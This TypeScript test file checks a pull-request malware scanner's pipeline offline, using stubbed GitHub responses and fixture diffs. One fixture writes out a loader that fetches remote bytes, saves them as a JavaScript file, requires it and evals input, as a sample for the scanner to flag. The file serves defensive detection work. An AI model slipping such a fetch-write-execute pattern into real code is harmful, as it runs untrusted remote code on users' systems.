'use strict';

// Runtime integration spec: drives the FULL PRScannerService.scanPR pipeline
// (M0 detectors → orchestrator → dedup → M1 shadow → enrich → report) offline
// by stubbing ONLY the GitHub fetch boundary (PRScannerService.fetchGitHub).
// All production code paths execute unchanged. Verifies identity anchor,
// evidence landing in level3.samples, and that M0 decisions are invariant under
// the shadow overlay (shadow OFF vs shadow ON).

import { describe, it, expect, afterEach } from 'vitest';
import { PRScannerService, type PRFile } from '../../core/engine/pr_scanner_service';

type ScanResult = Awaited<ReturnType<typeof PRScannerService.scanPR>>;
type Sample = { type: string; _file: string; origin: string; riskLevel: number; causalHypothesis?: { verdict?: string; hypothesis?: string }; causalChain?: string[]; metadata?: Record<string, unknown> };

const REPO = 'acme/app';
const PR = 1;

const POS_A = '--- a/a.js\n+++ b/a.js\n@@ -0,0 +1,2 @@\n+const b = await (await fetch(u)).arrayBuffer(); require("fs").writeFileSync("./m.js", b);\n+const laz = require(prefix + suffix);';
const POS_MAIN = '--- a/main.js\n+++ b/main.js\n@@ -0,0 +1,2 @@\n+require("./m.js");\n+if (c) console.log(eval(c));';

const NEG_A = '--- a/app.js\n+++ b/app.js\n@@ -0,0 +1,1 @@\n+const cfg = await (await fetch("https://harden.example/fixed")).text();';
const NEG_UTIL = '--- a/util.js\n+++ b/util.js\n@@ -0,0 +1,1 @@\n+const data = require(prefix + suffix); fs.writeFileSync("conf.json", data);';

function filesForPatch(patches: { filename: string; patch: string }[]): PRFile[] {
  return patches.map((p) => ({ filename: p.filename, status: 'added', patch: p.patch }));
}

function makeRouter(prFiles: Record<number, PRFile[]>) {
  return async (endpoint: string): Promise<unknown> => {
    const m = endpoint.match(/^\/repos\/[^/]+\/[^/]+\/pulls\/(\d+)(\/files)?$/);
    if (m && endpoint.includes('/files')) {
      const pr = Number(m[1]);
      return prFiles[pr] || [];
    }
    if (m && !endpoint.includes('?')) {
      const pr = Number(m[1]);
      return { head: { sha: `fixture-head-${pr}` }, user: { login: 'audit-user' }, additions: 2 };
    }
    if (endpoint.includes('/pulls?') && endpoint.includes('state=closed')) {
      return [];
    }
    throw new Error(`FIXTURE_NET:${endpoint.slice(0, 120)}`);
  };
}

function sanitizeSamples(samples: Sample[]) {
  return samples.map((s) => {
    const copy: Record<string, unknown> = {
      type: s.type,
      _file: s._file,
      riskLevel: s.riskLevel,
    };
    return copy;
  });
}

afterEach(() => {
  delete process.env.SENTINEL_X_SHADOW;
  // @ts-expect-error restore the real GitHub boundary
  delete PRScannerService.fetchGitHub;
});

describe('runtime integration: M1 shadow over the real scanPR pipeline', () => {
  it('ENTAILED evidence lands in level3.samples and the M0 decision is invariant', async () => {
    PRScannerService.fetchGitHub = makeRouter({
      [PR]: filesForPatch([
        { filename: 'a.js', patch: POS_A },
        { filename: 'main.js', patch: POS_MAIN },
      ]),
    });

    process.env.SENTINEL_X_SHADOW = 'on';
    const shadowed: ScanResult = await PRScannerService.scanPR(REPO, PR, 'fake-token');
    delete process.env.SENTINEL_X_SHADOW;
    process.env.SENTINEL_X_SHADOW = 'off';
    const plain: ScanResult = await PRScannerService.scanPR(REPO, PR, 'fake-token');
    delete process.env.SENTINEL_X_SHADOW;

    // --- M1 ran for real and entailed the download→write→require artifact ---
    expect(shadowed.m1Shadow.mode).toBe('REAL');
    expect(shadowed.m1Shadow.verdict?.verdict).toBe('ENTAILED');
    expect(shadowed.m1Shadow.verdict?.evidenceStrength).toBe('strong');
    expect(shadowed.m1Shadow.attached).toBeGreaterThan(0);
    expect(plain.m1Shadow.mode).toBe('SKIPPED');
    expect(plain.m1Shadow.attached).toBe(0);

    // --- Identity anchor: M1's filesSha256 IS M0's contentHash over the same PR ---
    expect(shadowed.m1Shadow.filesSha256).toMatch(/^[a-f0-9]{64}$/);
    expect(shadowed.m1Shadow.filesSha256).toBe(shadowed.level3.content_hash);
    expect(shadowed.m1Shadow.artifactSha256).toMatch(/^[a-f0-9]{64}$/);

    // --- Causal evidence bound to M0 findings, on files M1 actually analyzed ---
    const samples = shadowed.level3.samples as Sample[];
    const causal = samples.filter((s) => s.origin === 'causal');
    expect(causal.length).toBeGreaterThan(0);
    for (const c of causal) {
      expect(shadowed.m1Shadow.sourceFiles).toContain(c._file);
      expect(c.causalHypothesis?.verdict).toBe('ENTAILED');
      expect(c.causalChain).toBeDefined();
      expect(c.causalChain!.length).toBeGreaterThanOrEqual(3);
      expect(c.causalChain!.every((step) => typeof step === 'string' && step.length > 0)).toBe(true);
    }
    const mainJs = causal.find((c) => c._file === 'main.js');
    expect(mainJs).toBeDefined();
    expect(mainJs!.causalHypothesis!.verdict).toBe('ENTAILED');

    // --- Zero-regression: every presentational-only field, M0 remains byte-identical ---
    expect(shadowed.level1.status).toBe(plain.level1.status);
    expect(shadowed.level1.score).toBe(plain.level1.score);
    expect(shadowed.level1.primarySignal).toBe(plain.level1.primarySignal);
    expect(shadowed.level1.recommendedAction).toBe(plain.level1.recommendedAction);
    expect(shadowed.level1.findingCount).toBe(plain.level1.findingCount);
    expect(shadowed.level3.evidenceCount).toBe(plain.level3.evidenceCount);
    expect(shadowed.level2.productionCount).toBe(plain.level2.productionCount);
    expect(sanitizeSamples(shadowed.level3.samples as Sample[])).toEqual(sanitizeSamples(plain.level3.samples as Sample[]));
    expect(shadowed.level1.status).not.toBe('PASS');
  });

  it('NOT_ENTAILED attaches hypothesis (no fabricated chain) and stays invariant', async () => {
    PRScannerService.fetchGitHub = makeRouter({
      [PR + 1]: filesForPatch([
        { filename: 'app.js', patch: NEG_A },
        { filename: 'util.js', patch: NEG_UTIL },
      ]),
    });

    process.env.SENTINEL_X_SHADOW = 'on';
    const shadowed: ScanResult = await PRScannerService.scanPR(REPO, PR + 1, 'fake-token');
    delete process.env.SENTINEL_X_SHADOW;

    expect(shadowed.m1Shadow.mode).toBe('REAL');
    expect(shadowed.m1Shadow.verdict?.verdict).toBe('NOT_ENTAILED');
    // util.js carries DYNAMIC_REQUIRE, an M0 finding the verdict attaches to.
    expect(shadowed.m1Shadow.attached).toBeGreaterThan(0);
    const samples = shadowed.level3.samples as Sample[];
    for (const c of samples.filter((s) => s.origin === 'causal' && s.causalHypothesis?.hypothesis === 'H6a')) {
      expect(c.causalHypothesis?.verdict).toBe('NOT_ENTAILED');
      expect(c.causalChain).toBeUndefined();
      expect(shadowed.m1Shadow.sourceFiles).toContain(c._file);
    }
    expect(shadowed.level1.status).not.toBe('PASS');
  });

  it('when the shadow is disabled the runtime path is byte-identical to M0-only', async () => {
    PRScannerService.fetchGitHub = makeRouter({
      [PR]: filesForPatch([
        { filename: 'a.js', patch: POS_A },
        { filename: 'main.js', patch: POS_MAIN },
      ]),
    });

    process.env.SENTINEL_X_SHADOW = 'off';
    const off: ScanResult = await PRScannerService.scanPR(REPO, PR, 'fake-token');
    delete process.env.SENTINEL_X_SHADOW;
    const base = off; // M0-only reference

    // A second M0-only run reproduces the exact same decision (idempotence).
    process.env.SENTINEL_X_SHADOW = 'off';
    const off2: ScanResult = await PRScannerService.scanPR(REPO, PR, 'fake-token');
    delete process.env.SENTINEL_X_SHADOW;
    expect(off2.level1.status).toBe(base.level1.status);
    expect(off2.level1.score).toBe(base.level1.score);
    expect(off2.level1.findingCount).toBe(base.level1.findingCount);
    expect((off2.level3.samples as Sample[]).every((s) => s.origin !== 'causal')).toBe(true);
  });
});